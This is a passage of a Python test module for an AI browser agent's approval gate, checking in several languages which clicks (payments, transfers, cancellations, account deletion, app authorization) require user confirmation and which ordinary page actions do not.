"""The browser reads freely and asks at the one click that commits something.

Regression for the dead end of 2026-11-16: a read task ("search flights, do
not book anything") and an explicit cancellation both ended at once in
``fresh approval required`` with no card. The task's wording decided the gate,
and a chat in Bypass answered the gate's ticket itself, which the agent's own
gate then refused.
"""

from __future__ import annotations

import asyncio
import threading
from types import SimpleNamespace

import pytest

from dodaios.core.protocols import ToolResult
from dodaios.safety.bypass import asks_first
from dodaios.safety.reversibility import autonomy_origin
from dodaios.society.browser.commit_gate import (
    CommitMemory,
    blocker_hint,
    commit_step,
    payment_step,
)
from dodaios.society.browser.commit_target import (
    describe_node,
    describe_target,
    says_the_same,
)
from dodaios.society.parked_calls import park, yes_refs

PLAY = "https://play.google.com/store/account/subscriptions"
PAGE_TEXT = (
    "Abo kündigen? SuperGrok 33,99 €/Monat. "  # i18n-allow: page text
    "Dein Abo endet am 1. Dezember."  # i18n-allow: page text
)
CANCEL = {
    "tag": "button",
    "type": "",
    "role": "",
    "href": "",
    "label": "Abo kündigen",  # i18n-allow: a page label
    "context": PAGE_TEXT,
    "field": "",
    "in_dialog": "1",
}


def _button(label: str, context: str = "", **extra: str) -> dict[str, str]:
    return {"tag": "button", "type": "", "role": "", "href": "", "label": label,
            "context": context, "field": "", **extra}


# ------------------------------------------------------------------ what commits


@pytest.mark.parametrize(
    ("label", "kind"),
    [
        ("Cancel subscription", "cancel"),
        ("Abo kündigen", "cancel"),  # i18n-allow: a page label
        ("Buy now", "buy"),
        ("Zahlungspflichtig bestellen", "buy"),  # i18n-allow: a page label
        ("Place your order", "buy"),
        ("Submit order", "buy"),
        ("Confirm and pay", "buy"),
        ("Zahlung bestätigen", "transfer"),  # i18n-allow: a page label
        ("Send $50", "transfer"),
        ("Close my bank account", "close_account"),
        ("Book now", "book"),
        ("Send", "send"),
        ("Nachricht senden", "send"),  # i18n-allow: a page label
        ("Post", "publish"),
        ("Delete account", "close_account"),
        ("Authorize app", "authorize"),
        ("Zugriff erlauben", "authorize"),  # i18n-allow: a page label
        ("Datei löschen", "delete"),  # i18n-allow: a page label
        ("Confirm", "confirm"),
        ("Bestätigen", "confirm"),  # i18n-allow: a page label
    ],
)
def test_a_committing_control_is_recognised_by_its_own_label(label, kind):
    step = commit_step("click", {"index": 4}, _button(label), PLAY)
    assert step is not None and step.kind == kind
    assert step.host == "play.google.com"


@pytest.mark.parametrize(
    "label",
    [
        "Search", "Next", "Show flights", "Business", "Cancel", "Close", "Sign in",
        "Filters", "Sort by price", "Details", "Keep subscription", "Manage",
        "Booking details", "View post", "How to pay", "Payment methods", "Add payment method",
        "Allow all cookies",
        "Suchen", "Weiter", "Abbrechen",  # i18n-allow: page labels
    ],
)
def test_ordinary_page_work_is_not_a_commit(label):
    assert commit_step("click", {"index": 1}, _button(label), PLAY) is None


@pytest.mark.parametrize(
    ("kind", "labels"),
    [
        ("buy", "立即支付 支付¥99.00 确认付款 去结算 結帳 提交订单 立即購買 下单 开通会员 续费"),
        ("transfer", "转账 確認轉帳 提现 立即充值 确认收货 发红包"),
        ("cancel", "取消订阅 取消訂閱 退订 取消我的订单 取消预订 关闭自动续费"),
        ("close_account", "注销账号 註銷帳號 确认注销账户 删除我的账号 关闭账户 永久删除账号"),
        ("authorize", "授权 同意授权 授权并登录 允许访问 允許"),
        ("send", "发送 发送邮件 傳送 提交 送出 回复"),
        ("publish", "发布 發佈 发表评论 分享"),
        ("delete", "删除 刪除 永久删除 确定删除 删除历史记录 清空回收站"),
        ("accept", "同意并继续 接受 立即注册 创建账号"),
        ("book", "预订 立即預約"),
        ("confirm", "确认 確認"),
    ],
)
def test_a_chinese_control_is_recognised_by_its_own_label(kind, labels):
    """The interface speaks Chinese, so its pages ask as those of the other languages do."""
    for label in labels.split():
        step = commit_step("click", {"index": 4}, _button(label), PLAY)
        assert step is not None and step.kind == kind, label
        assert step.label == label, "the card shows the page's own words"


@pytest.mark.parametrize(
    "labels",
    [
        "取消 关闭 返回 下一步 继续 搜索 筛选 查看详情 更多 编辑 保存 登录 退出登录 设置 确定",
        # A deed with a noun behind it is a thing, and one that is done is a report.
        "支付方式 选择支付方式 支付宝 付款码 支付记录 購買紀錄 修改支付密码 提现明细 购买须知",
        "支付成功 支付失败 支付中 已支付 待支付 已删除 最近删除 已发送 发送记录 发布时间 发布会",
        "我的订阅 管理订阅 我的订单 订单详情 全部订单 购物车 加入购物车 会员中心 账号设置 切换账号",
        "如何支付 不同意 拒绝 暂不购买 取消关注 取消选择 保留订阅 稍后再说 获取验证码 清空条件",
    ],
)
def test_ordinary_chinese_page_work_is_not_a_commit(labels):
    for label in labels.split():
        assert commit_step("click", {"index": 1}, _button(label), PLAY) is None, label


@pytest.mark.parametrize(
    ("label", "context", "kind"),
    [
        ("确定", "确定要删除这3张照片吗？", "delete"),
        ("是", "是否取消订阅？", "cancel"),
        ("确定", "确定要注销账号吗？注销后数据将无法恢复。", "close_account"),
        ("确定", "您将支付 ¥99.00", "buy"),
        ("继续", "将从您的银行卡扣款 99元，是否继续？", "buy"),
        ("提交", "合计：¥128.00", "buy"),
        ("确认", "向张三转账 500 元？", "transfer"),
        ("同意", "示例应用 申请获取您的账号信息和照片", "authorize"),
        ("确定", "删除成功", ""),
        ("知道了", "支付成功，订单已提交", ""),
        ("取消", "确定要删除这3张照片吗？", ""),
        ("好的", "您可以随时取消订阅。", ""),
        ("确定", "是否保存修改？", ""),
        ("允许", "example.com 想要获取您的位置", ""),
        ("同意", "我们使用 Cookie 来改善您的体验", ""),
    ],
)
def test_a_yes_to_a_chinese_question_commits_what_it_asks(label, context, kind):
    step = commit_step("click", {}, _button(label, context, in_dialog="1"), PLAY)
    assert (step.kind if step else "") == kind
    if step:
        assert step.context.startswith(context[:2]), "quoted as the page says it"
        assert step.confirms or label in ("提交", "继续", "同意")


def test_opening_a_chinese_list_entry_is_free_and_its_short_button_is_not():
    for title in ("删除旧文件的通知邮件请查收", "转账提醒：您的工资已到账，请注意查收"):
        for tag, role in (("li", ""), ("div", "row"), ("tr", "")):
            entry = {**_button(title), "tag": tag, "role": role}
            assert commit_step("click", {"index": 1}, entry, PLAY) is None, title
    assert commit_step("click", {"index": 1}, {**_button("删除"), "tag": "li"}, PLAY) is not None


def test_a_chinese_card_field_asks_and_a_chinese_search_is_free():
    for field in ("text 信用卡号", "text 銀行卡號", "text 安全码", "text 有效期"):
        assert payment_step("input", {"text": "x"}, {"field": field}, PLAY) is not None, field
    for field in ("text 姓名", "text 收货地址", "text 验证码", "text 账号"):
        assert payment_step("input", {"text": "x"}, {"field": field}, PLAY) is None, field
    search = {"tag": "input", "type": "search", "label": "", "field": "text 搜索商品"}
    assert commit_step("input", {"text": "耳机\n"}, search, PLAY) is None


def test_a_plain_yes_commits_only_what_its_dialog_is_about():
    assert commit_step("click", {}, _button("Yes"), PLAY) is None
    saved = _button("OK", "Your filters were saved.", in_dialog="1")
    assert commit_step("click", {}, saved, PLAY) is None
    asked = _button("Yes", "Cancel subscription? SuperGrok", in_dialog="1")
    step = commit_step("click", {}, asked, PLAY)
    assert step is not None and step.kind == "cancel"
    # The same words around a step of a form are not a question to answer.
    in_form = _button("OK", "Cancel subscription or keep it")
    assert commit_step("click", {}, in_form, PLAY) is None
    for label in ("Continue", "Next", "Weiter"):  # i18n-allow: page labels
        step_of_form = _button(label, "Jetzt buchen und bezahlen", in_dialog="1")  # i18n-allow
        assert commit_step("click", {}, step_of_form, PLAY) is None


def test_a_link_that_only_opens_a_page_is_not_a_commit():
    link = _button("Cancel subscription", tag="a", href="/subscriptions/cancel")
    assert commit_step("click", {}, link, PLAY) is None
    assert commit_step("click", {}, {**link, "role": "button"}, PLAY) is not None
    # A button drawn as a link leads to the page it stands on.
    for own in ("#", "", "#now", PLAY, f"{PLAY}#", "?"):
        assert commit_step("click", {}, {**link, "href": own}, PLAY) is not None


def test_a_cookie_banner_is_not_an_acceptance_card():
    banner = _button("Accept all", "We use cookies to improve your experience.")
    assert commit_step("click", {}, banner, PLAY) is None
    terms = _button("Accept", "Terms of service for the new plan")
    assert commit_step("click", {}, terms, PLAY).kind == "accept"


def test_enter_in_a_search_field_is_free_and_enter_on_a_send_form_asks():
    search = _button("Search", field="search q Search flights")
    assert commit_step("send_keys", {"keys": "Enter"}, search, PLAY) is None
    # A page that calls its field "q" still sells something with it.
    sale = _button("Buy now", field="q")
    assert commit_step("send_keys", {"keys": "Enter"}, sale, PLAY).kind == "buy"
    send = _button("Send message", "To: Sam", field="text body")
    assert commit_step("send_keys", {"keys": "Enter"}, send, PLAY).kind == "send"
    assert commit_step("send_keys", {"keys": "Tab"}, send, PLAY) is None
    # A search whose button says "Submit" is still a search.
    for label in ("Submit", "Submit search", "Send", "Absenden"):  # i18n-allow: page labels
        for named in ("search q Search products", "text Wonach suchst du?"):  # i18n-allow
            lookup = _button(label, field=named)
            assert commit_step("send_keys", {"keys": "Enter"}, lookup, PLAY) is None
            assert commit_step("click", {}, lookup, PLAY).kind == "send"
    sale = _button("Submit", "Order total $55.00", field="q")
    assert commit_step("send_keys", {"keys": "Enter"}, sale, PLAY).kind == "buy"


@pytest.mark.parametrize(
    ("label", "context"),
    [
        ("Authorize", "RideLog will be able to: view your profile, see their location"),
        ("Authorize RideLog", "RideLog will: read your messages, send notifications"),
        ("Yes, allow access", "RideLog will: read your messages, send notifications"),
        ("Grant access", "Connect RideLog to your account. It will: read your messages, "
                         "send notifications, post for you"),
        ("Allow access", "RideLog will read and write all your files. We use cookies to keep "
                         "you signed in."),
        ("Zugriff erlauben", "RideLog erhält Zugriff auf: Nachrichten, "  # i18n-allow: page text
                             "Standort, Benachrichtigungen"),  # i18n-allow: page text
        ("Yes", "Authorize RideLog to see your location and activities?"),
    ],
)
@pytest.mark.parametrize("dialog", ["", "1"])
def test_a_button_that_gives_access_asks_whatever_stands_beside_it(label, context, dialog):
    """A location, notifications or cookies among the wishes make it no small choice."""
    if label != "Yes" or dialog:
        step = commit_step("click", {}, _button(label, context, in_dialog=dialog), PLAY)
        assert (step.kind, step.severity) == ("authorize", "confirm")
    submit = _button("Submit", context, in_dialog=dialog)
    assert commit_step("click", {}, submit, PLAY) is not None


@pytest.mark.parametrize(
    ("label", "context"),
    [
        ("Accept and authorize", "RideLog will be able to: view your profile, see their location"),
        ("Agree & Authorize", "RideLog. Files, messages, notifications"),
        ("Aceptar y autorizar", "RideLog podrá ver tu perfil y tu ubicación"),  # i18n-allow
        *((label, "Connect RideLog. Do you authorize RideLog to post and see your location?")
          for label in ("Confirm", "Confirm access", "Bestätigen")),  # i18n-allow: a page label
    ],
)
@pytest.mark.parametrize("dialog", ["", "1"])
def test_a_yes_that_lets_an_app_in_asks_by_mode_beside_a_location(label, context, dialog):
    step = commit_step("click", {}, _button(label, context, in_dialog=dialog), PLAY)
    assert (step.kind, step.severity) == ("confirm", "ask")
    refused = _button("Don't authorize", context, in_dialog=dialog)
    assert commit_step("click", {}, refused, PLAY) is None
    # The site's own wish to know the place stays free.
    place = _button("Allow", "Example Maps wants to know your location", in_dialog=dialog)
    assert commit_step("click", {}, place, PLAY) is None


@pytest.mark.parametrize("tool", ["Close", "Zoom"])
def test_turning_the_pages_of_a_dialog_with_a_price_stays_free(tool):
    names = ("Previous", "Prev", "‹ Previous", "Anterior", "Vorheriges", "Next", tool)  # i18n-allow
    for label in names:
        buttons = "\n".join(dict.fromkeys((label, "Previous", "Next", "Close", tool)))
        photo = _button(label, "Photo 3 of 9 Buy my bike for $50?", in_dialog="1", buttons=buttons)
        assert commit_step("click", {}, photo, PLAY) is None


@pytest.mark.parametrize(
    ("label", "wall"),
    [
        ("Einverstanden", "News mit Werbung. Wie gewohnt mit Werbung und "  # i18n-allow
                          "Tracking. Pur: für 1,20 € / Woche Jetzt abonnieren"),  # i18n-allow
        ("De acuerdo", "Con tu acuerdo usamos cookies. Navega sin publicidad por 2,99 € al mes"),
        ("Accept all", "Accept cookies and read for free or pay £5 a month to reject them "
                       "Already a subscriber? Sign in"),
        ("Continue", "We use cookies. Accept them or pay £5 a month? Read more"),
        ("Yes, I agree", "We and our partners use cookies. Read without ads for $3 a month"),
    ],
)
def test_the_price_on_a_cookie_wall_is_not_what_a_yes_pays(label, wall):
    assert commit_step("click", {}, _button(label, wall, in_dialog="1"), PLAY) is None
    paid = _button("Subscribe", wall, in_dialog="1")
    assert commit_step("click", {}, paid, PLAY).severity == "confirm"
    # Cookies one can eat are an order.
    order = _button(label, "Chocolate chip cookies. Pay $55.00 now?", in_dialog="1")
    assert commit_step("click", {}, order, PLAY).severity == "confirm"


def test_no_label_no_gate_and_other_actions_never_commit():
    assert commit_step("click", {"index": 2}, None, PLAY) is None
    assert commit_step("input", {"text": "Cancel subscription"}, CANCEL, PLAY) is None
    assert commit_step("navigate", {"url": PLAY}, CANCEL, PLAY) is None
    # A page may give its button any type, also the worker's word for a message box.
    odd = _button("Confirm", type="composer")
    assert commit_step("click", {"index": 2}, odd, PLAY).kind == "confirm"


def test_the_card_says_what_is_clicked_where_and_what_the_page_says():
    step = commit_step("click", {"index": 7}, CANCEL, PLAY)
    assert step.summary.startswith('Click "Abo kündigen" on play.google.com: ')  # i18n-allow
    assert "SuperGrok 33,99 €/Monat" in step.summary


def test_the_card_quotes_a_dialog_or_a_typed_message_but_not_a_forms_field_labels():
    """Seen live: a form's text is its field labels, which says nothing about the click."""
    form = _button("Submit order", "Customer name: Telephone: E-mail address: Submit order")
    step = commit_step("click", {"index": 9}, form, "https://httpbin.org/forms/post")
    assert step.kind == "buy" and step.context == ""
    assert step.summary == 'Click "Submit order" on httpbin.org'
    message = _button("Enter", "See you at eight", type="composer", field="textbox")
    typed = commit_step("send_keys", {"keys": "Enter"}, message, PLAY)
    # Enter in a message box with text in it sends that text: the card quotes it.
    assert typed.kind == "send" and typed.context == "See you at eight"
    assert typed.summary == "Press Enter on play.google.com: See you at eight"


CONSENT = "Example App wants to access your account"
QUESTION = "Pay 480,00 EUR to Mallory Ltd. from your account?"


@pytest.mark.parametrize(
    ("label", "context", "kind"),
    [
        ("Allow", CONSENT, "authorize"),
        ("Accept", CONSENT, "authorize"),
        ("Continue", CONSENT, "authorize"),
        ("Yes", "Do you want to transfer 5.000 € to Mallory?", "transfer"),
        ("Confirm", "You will be charged $49.99 for the plan", "buy"),
    ],
)
def test_a_yes_to_money_or_account_access_always_asks(label, context, kind):
    step = commit_step("click", {}, _button(label, context, in_dialog="1"), PLAY)
    assert step.kind == kind and step.severity == "confirm"


@pytest.mark.parametrize(
    ("label", "context"),
    [
        *((label, QUESTION) for label in (
            "Withdraw", "Approve payment", "Place bid", "Release", "Go", "Do it", "Submit",
            "Accept", "Send", "Continue", "Tramitar pedido", "Los geht's",  # i18n-allow
        )),
        *((label, "") for label in (
            "Approve transaction", "Sell now", "Swap", "Execute trade", "Allow and continue",
            "Grant permissions", "Remove account", "Zahlung freigeben",  # i18n-allow: page labels
            "Gebot abgeben", "Auszahlen", "Zahlen", "Lastschrift autorisieren",  # i18n-allow
            "Konto auflösen", "Konto endgültig löschen", "Realizar pago",  # i18n-allow
            "Efetuar pagamento", "Finalizar pagamento", "Excluir minha conta",  # i18n-allow
        )),
        ("Do it", "480,00 EUR will be transferred to Mallory"),
        ("Go", "The small print. " * 60 + "Pay 4999 EUR to Mallory?"),
        ("OK", "Your card has been checked. Pay 480 EUR to Mallory?"),
        ("OK", "Transfer 480 EUR to Mallory"),
        ("Yes", "Print photos for $55.00?"),
        ("Yes", "Print the receipt and pay $55.00?"),
        ("Yes", "Release $50 to Mark?"),
        ("Yes", "Leave a tip of $5?"),
        ("Yes", "Release $50 to Print Shop Ltd?"),
    ],
)
def test_the_question_decides_whatever_the_button_says(label, context):
    step = commit_step(
        "click", {}, _button(label, context, in_dialog="1" if context else ""), PLAY
    )
    assert step is not None and step.severity == "confirm"
    if "4999" in context:
        assert "4999 EUR" in step.summary  # A sum far down the dialog is on the card too.


@pytest.mark.parametrize("dialog", ["", "1"])
@pytest.mark.parametrize(
    ("label", "context"),
    [
        # A page that states the deed asks as well as one that puts a question.
        ("Submit", "Review your transfer You are about to send $500.00 to John Smith."),
        ("Submit", "From Checking To John Smith Transfer amount $500.00"),
        ("Submit", "Your basket Pen Paper Total $55.00"),
        ("Proceed", "You are about to transfer 480 EUR to Bob Miller. This cannot be undone."),
        ("OK", "Transfer 480 EUR to Bob Miller. This cannot be undone."),
        ("Looks good", "You're sending $500 to John Smith."),
        ("Ausführen", "Sie sind dabei, 480 EUR an Bob zu überweisen."),  # i18n-allow
        # Without a sum, and in other currencies.
        ("Yes", "Are you sure you want to transfer the money to Bob Miller?"),
        ("Yes", "Do you want to buy this item now?"),
        ("Yes", "Are you sure you want to sell 10 shares of ACME?"),
        ("Yes", "Do you want to send 500 AUD to Bob Miller?"),
        ("Yes", "Pay 9 000 kr to Sven?"),
        ("Yes", "Send ₩50,000 to Kim?"),
        ("Sí", "¿Quieres transferir 500 pesos a Juan?"),  # i18n-allow: page text
        # The account, however the button is called.
        ("Delete", "Are you sure you want to delete your account? This cannot be undone."),
        ("Delete", "Your account will be permanently deleted."),
        ("Löschen", "Möchten Sie Ihr Konto wirklich löschen?"),  # i18n-allow: page text
        ("Goodbye", "Are you sure you want to delete your account?"),
        ("Submit", "We will delete your account within 24 hours."),
        ("Confirm", "Confirm the deletion of your account."),
        ("Löschen", "Konto löschen Dieser Schritt ist endgültig."),  # i18n-allow: page text
        ("Proceed", "The payee has been checked. 99 EUR will be deducted from your balance."),
        # What an app asks for on its consent screen.
        ("Accept", "Permissions requested. Example App would like to: Read your mail. "
                   "Send mail as you."),
        ("Continue", "Example App wants to see and edit your files."),
    ],
)
def test_a_statement_about_money_or_the_account_asks_like_a_question(label, context, dialog):
    button = _button(label, f"{context} Cancel {label}", in_dialog=dialog)
    step = commit_step("click", {}, button, PLAY)
    assert step is not None and step.severity == "confirm"
    for amount in ("$500.00", "$55.00", "480 EUR", "9 000 kr", "₩50,000"):
        assert amount not in context or amount in step.summary  # The whole sum, on every card.


INSTALL = (
    "Install Example App on your account example-org with these permissions: "
    "Read and write access to administration, code"
)
BANK_FORM = "Recipient name Recipient IBAN Amount (EUR) Reference"


@pytest.mark.parametrize(
    ("label", "context", "dialog", "kind"),
    [
        # The verb behind other words, or at the end of a German label.  # i18n-allow
        *((label, "Gesamtsumme 55,00 €", "", "buy") for label in (  # i18n-allow: page text
            "55,00 € zahlen", "Jetzt 55,00 € zahlen", "Mit Kreditkarte zahlen",  # i18n-allow
            "Sicher zahlen", "SICHER ZAHLEN", "Einkauf abschließen",  # i18n-allow: page labels
        )),
        *((label, "", "", "buy") for label in ("Yes, pay", "OK, buy now", "Securely pay",
                                               "Tap to pay", "Renew for $8.00",
                                               "Renew subscription", "Agree and pay $5",
                                               # A picture, a price or "1-tap" before the verb.
                                               "🔒 Pay", "→ Buy", "$55.00 · Pay",
                                               "1-tap buy", "One-click buy")),
        ("Review and confirm payment", "", "", "transfer"),
        ("Zahlung über 480 EUR freigeben", "", "", "transfer"),  # i18n-allow: a page label
        ("Renew now", "Your plan Total $12.00", "", "buy"),
        ("Top up $50", "", "", "transfer"),
        ("Submit", "Chocolate chip cookies Order total $55.00", "", "buy"),
        ("Finalize", "Order total $55.00", "", "buy"),
        ("Submit", "Delete account Password", "", "close_account"),
        ("Permanently delete", "Delete your account. Once you delete it, all files are gone.", "",
         "close_account"),
        *(("Yes, delete it", "This action permanently deletes your account.", dialog,
           "close_account") for dialog in ("", "1")),
        ("I understand, delete", "Deleting your account is permanent.", "1", "close_account"),
        ("Close", "Do you want to close your account?", "1", "close_account"),
        ("Schließen", "Möchten Sie Ihr Konto schließen?", "1", "close_account"),  # i18n-allow
        ("Install & Authorize", INSTALL, "", "authorize"),
        ("Install", INSTALL, "", "authorize"),
        # The sum is typed into a field of the form.
        ("Submit", BANK_FORM, "", "transfer"),
        ("Absenden", "Empfänger IBAN Betrag (EUR)", "", "transfer"),  # i18n-allow: page text
        # A long order above its last step.
        ("Submit", "Blue pen. " * 200 + "Order total $55.00", "", "buy"),
        ("Complete booking", "Your trip Total $219.00", "", "buy"),
    ],
)
def test_everyday_buttons_for_money_and_the_account_always_ask(label, context, dialog, kind):
    step = commit_step("click", {}, _button(label, context, in_dialog=dialog), PLAY)
    assert step is not None and (step.kind, step.severity) == (kind, "confirm")


@pytest.mark.parametrize(
    "behind", ["Total $55.00", "Secure checkout", "Visa ending 4242", "Need any help with it?"]
)
@pytest.mark.parametrize(
    "label",
    ["Place order", "Complete purchase", "Send money", "Confirm payment", "Delete account",
     "Make payment", "Confirm order"],
)
def test_a_second_line_on_a_button_changes_nothing_about_the_first(label, behind):
    step = commit_step("click", {}, _button(f"{label}\n{behind}"), PLAY)
    assert step is not None and step.severity == "confirm"
    assert f"{label} {behind}" in step.summary


@pytest.mark.parametrize(
    "label",
    ["Place order arrow_forward", "Complete your order Processing", "Submit payment arrow_forward",
     "🛒 Order now", "🛒 Order", "💸 Transfer money", "🎫 Order tickets"],
)
def test_an_icon_beside_the_deed_changes_nothing_about_it(label):
    step = commit_step("click", {}, _button(label), PLAY)
    assert step is not None and step.severity == "confirm"


@pytest.mark.parametrize(
    "label",
    ["📦 Order history", "🧾 Order status", "💸 Transfer history", "🏷 Order by price",
     "📦 Order #1234", "🛒 Purchase protection", "📚 Book list", "📈 Share price",
     "⬇ Transferir modelo"],  # i18n-allow: a page label
)
def test_a_picture_before_a_thing_makes_no_deed_of_it(label):
    assert commit_step("click", {}, _button(label), PLAY) is None


MAIL_WINDOW = _button(
    "", "New message To", in_dialog="1", writes="1",
    message="Hi Ruth, did you already pay the 480 EUR invoice?",
    buttons="Attach files\nInsert emoji\nBold\nSend",
)
CHAT_WINDOW = _button(
    "", "Ruth I would like to see your calendar. Can you pay the 480 EUR invoice today?",
    in_dialog="1", writes="1", buttons="Emoji\nAttach file\nSend",
)
APPLICATION = _button("", "We would like to see your portfolio files. Name")
NEWS = _button("", "Example would like to send you news. You can manage your e-mail preferences.")


@pytest.mark.parametrize(
    ("labels", "window"),
    [
        (("Attach files", "Insert emoji", "Bold", "Send"), MAIL_WINDOW),
        (("Emoji", "Attach file", "Send"), CHAT_WINDOW),
        *((("Send", "Reply", "Senden"), {**CHAT_WINDOW, "context": f"Ruth {said}"})  # i18n-allow
          for said in (
              "Your plan renews tomorrow and you will be charged 49 EUR.",
              "Are you going to pay the 480 EUR invoice?", "Can you send money? 50 EUR is fine.",
              "Do you want to delete your account?", "You're paying 15 EUR too much",
              # Reads like the title or the fields of a window that sends money.
              "Send money to Bob please, 50 EUR", "You're sending $50 too much every month",
              "Amount: 480 EUR, recipient: Bob",
        )),
        # A chat has one field, whatever the page calls it.
        *((("Emoji", "Attach file", "Send"), {**CHAT_WINDOW, "writes": "", "fields": field,
                                              "context": "Ruth Do you want to pay 480 EUR?"})
          for field in ("text Aa", "text off Ask a question...", "text Say something",
                        "text Text eingeben")),  # i18n-allow: page text
        (("Enviar",), _button("", "Ruth ¿Quieres pagar 50 EUR?", writes="1")),  # i18n-allow
        (("Submit", "Send"), {**CHAT_WINDOW, "context": "Ruth Will I be charged 49 EUR?"}),
        *((("Send",), _button("", "Ruth You will be charged 49 EUR", in_dialog="1", fields=field))
          for field in ("text Leave a note", "text Your note to the seller")),
        (("Submit return request", "Submit for approval", "Submit claim"),
         _button("", "Order total $55.00 Reason")),
        (("Upload résumé", "Next step", "Submit application", "Submit"), APPLICATION),
        (("Next", "Get started", "Sign up"), NEWS),
        (("Black", "Blue"), _button("", "Shirt Buy 2, pay 25 EUR?", in_dialog="1",
                                    buttons="Black\nBlue\nAdd to cart")),
        (("Labels", "Create"), _button("", "New issue Customer will be charged 49 EUR twice",
                                       writes="1", buttons="Labels\nAssignee\nCreate")),
        (("Submit", "Confirm"), _button("", "E-mail You can delete your account at any time.")),
        (("Yes", "OK", "Allow"), _button("", "Allow Example to send you notifications?",
                                         in_dialog="1")),
        (("Yes, sign me up",), _button("", "Save $50 on your first order!", in_dialog="1")),
        (("Close",), _button("", "Close your account settings?", in_dialog="1")),
        (("Alle Zahlen", "Zahlen und Fakten"), _button("", "")),  # i18n-allow: page labels
        (("OK",), _button("", "Invoice 12 Total $500 Status unpaid", in_dialog="1")),
        (("Submit", "OK"), _button("", "Name Bio Submit Delete account",
                                   buttons="Submit\nDelete account")),
    ],
)
def test_everyday_windows_raise_no_card_nobody_can_switch_off(labels, window):
    for label in labels:
        step = commit_step("click", {}, {**window, "label": label}, PLAY)
        assert step is None or step.severity == "ask", label


@pytest.mark.parametrize("title", ["Send money", "SEND MONEY", "You're sending $50.00"])
def test_a_window_that_sends_money_asks_also_with_a_note_field(title):
    window = _button("Send", f"{title} To Ruth Meyer $50.00 Note", in_dialog="1", writes="1")
    assert commit_step("click", {}, window, PLAY).severity == "confirm"


@pytest.mark.parametrize(
    ("context", "extra"),
    [
        ("Close Send money to Ruth Meyer $50.00 Note", {"writes": "1"}),
        ("New transfer Note", {"writes": "1", "fields": "text Recipient\nnumber Amount (EUR)"}),
        ("Transfer 480 EUR to Ruth Meyer?", {"fields": "text numeric one-time-code Code"}),
        ("Transfer 480 EUR to Ruth Meyer?", {"fields": "text Reference"}),
        ("Transfer 480 EUR to Ruth Meyer?", {"fields": "text What's it for?"}),
    ],
)
def test_a_field_of_a_payment_makes_no_chat_of_its_window(context, extra):
    window = _button("Send", context, in_dialog="1", **extra)
    assert commit_step("click", {}, window, PLAY).severity == "confirm"


@pytest.mark.parametrize(
    "context",
    ["Transfer 480 EUR to Ruth Meyer? Note", "Review You are about to send $500.00 to Ruth Note",
     "Your basket Pen Total $55.00 Notes for the courier",
     "We are sorry to see you go. Do you really want to delete your account? Reason"],
)
def test_submit_in_a_window_with_only_a_note_still_moves_the_money(context):
    window = _button("Submit", context, in_dialog="1", writes="1")
    assert commit_step("click", {}, window, PLAY).severity == "confirm"


@pytest.mark.parametrize(
    ("label", "kind"),
    [
        *((label, {"tag": "tr", "role": "row"}) for label in (
            "Example Bank Action needed: confirm your payment",
            "Airline Booking confirmed. Manage your booking and pay for extra bags",
            "Newsletter 5 ways to save money and pay less tax",
        )),
        ("Accounting Please approve the payment run for March", {"tag": "div", "role": "option"}),
        ("Book flights and pay deposit", {"tag": "li"}),
        ("9am Call accountant and pay taxes", {"tag": "td", "role": "gridcell"}),
        ("How do I complete my payment?", {}),
        ("Can I change my order and pay later?", {}),
        ("ACME-14 Submit payment button is grey", {}),
        ("Confirm order dialog has no title", {}),
        ("Confirm order e-mail is missing the total", {}),
        ("Reminder: confirm your payment", {"tag": "span"}),
        ("Mit Kreditkarte zahlen", {"tag": "input", "type": "radio"}),  # i18n-allow: a label
        ("Pay with card", {"tag": "label"}),
        ("Please transfer 480 EUR to the usual account until Friday.",
         {"tag": "div", "role": "textbox"}),
        ("As a user I want to pay with card", {"tag": "p", "role": "textbox"}),
    ],
)
def test_opening_an_entry_or_making_a_choice_commits_nothing(label, kind):
    """A mail, a task, a help question, a draft: their words talk about a deed."""
    step = commit_step("click", {"index": 1}, {**_button(label), **kind}, PLAY)
    assert step is None or step.severity == "ask"


@pytest.mark.parametrize(
    ("label", "kind"),
    [
        ("Delete my account", {"tag": "li"}), ("Buy now", {"tag": "div", "role": "option"}),
        ("Publish this page for everyone on the web", {"tag": "button", "role": "switch"}),
        ("Pay $55.00 now and agree to the terms of service", {}),
        ("Pay with your saved card ending 4242", {"tag": "li", "role": "button"}),
    ],
)
def test_a_short_entry_and_a_switch_act_like_a_button(label, kind):
    assert commit_step("click", {"index": 1}, {**_button(label), **kind}, PLAY) is not None


def test_the_card_quotes_the_message_a_window_sends():
    step = commit_step("click", {}, {**MAIL_WINDOW, "label": "Send"}, PLAY)
    assert "did you already pay the 480 EUR invoice?" in step.summary


@pytest.mark.parametrize("label", ["Yes", "Proceed", "OK"])
@pytest.mark.parametrize(
    ("context", "kind"),
    [
        ("Are you sure you want to delete all 240 photos?", "delete"),
        ("You are about to delete 240 photos. This cannot be undone.", "delete"),
        ("Are you sure you want to publish this post?", "publish"),
        ("Photos Remove this device from your account?", "delete"),
        ("¿Seguro que quieres eliminar las 240 fotos?", "delete"),  # i18n-allow: page text
    ],
)
def test_a_yes_commits_the_deed_wherever_the_question_names_it(label, context, kind):
    step = commit_step("click", {}, _button(label, context, in_dialog="1"), PLAY)
    assert step is not None and step.kind == kind and step.severity == "ask"


@pytest.mark.parametrize(
    ("label", "context", "dialog"),
    [
        ("Change card", QUESTION, "1"),
        ("No, thanks", QUESTION, "1"),
        ("Show details", QUESTION, "1"),
        ("Plan details", QUESTION, "1"),
        ("🧾 Order status", QUESTION, "1"),
        ("Betrag ändern", QUESTION, "1"),  # i18n-allow: a page label
        ("Next", QUESTION, ""),
        ("Next", "Photo 3 of 9 Buy my bike for $50?", "1"),
        ("Next message", "You will be charged 49 EUR tomorrow", "1"),
        *((label, question, "1") for label in ("Yes", "OK", "Archive") for question in (
            "Print order 12, total $55.00?", "Archive order 12 ($55.00)?",
            "Rechnung 12 (55,00 €) drucken?",  # i18n-allow: page text
            "Invoice 12, total $55.00. Do you want to archive it?", "Mark order 12 ($55) as sent?",
            "Leave checkout? Total $55.00", "Add Pen ($5.00) to your cart?",
        )),
        ("Top up", "Balance $5.00", ""),
        ("Trade", "Markets", ""),
        ("Apply", "Order total $49.99 Have a promo code? Apply", ""),
        ("View cart", "Your cart Pen $5.00 Order total $5.00 Checkout", "1"),
        ("Got it", "Your order of $49.99 will be delivered tomorrow", "1"),
        ("OK", "Your transfer of 480 EUR was completed.", "1"),
        ("OK", "We could not process your payment. Please try again.", "1"),
        ("Add to cart", "Buy 2 for $30. Free shipping", ""),
        ("Shop now", "Buy 2 for $30. Free shipping", "1"),
